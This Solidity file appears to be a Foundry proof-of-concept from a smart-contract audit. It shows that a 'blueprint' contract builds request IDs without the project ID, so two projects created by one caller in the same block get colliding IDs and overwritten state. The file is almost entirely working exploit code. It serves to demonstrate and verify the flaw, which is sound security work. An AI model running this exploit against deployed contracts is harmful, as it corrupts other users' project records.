// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xBEEF);
        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";
        string memory url = "https://example.com";

        // Two distinct projects, same user, same block, same base64RecParam.
        // requestID = keccak(timestamp, user, base64RecParam, chainid) omits projectId/serverURL.
        vm.startPrank(attacker);
        bytes32 reqA = blueprint.createProjectIDAndProposalRequest(pidA, rec, url);
        bytes32 reqB = blueprint.createProjectIDAndProposalRequest(pidB, rec, url);
        vm.stopPrank();

        assertEq(reqA, reqB, "requestIDs did not collide");
        assertEq(blueprint.getLatestProposalRequestID(attacker), reqB, "latest request not overwritten");

        (, bytes32 storedA,) = blueprint.getProjectInfo(pidA);
        (, bytes32 storedB,) = blueprint.getProjectInfo(pidB);
        assertEq(storedA, storedB, "projects do not share the colliding requestID");
    }
}

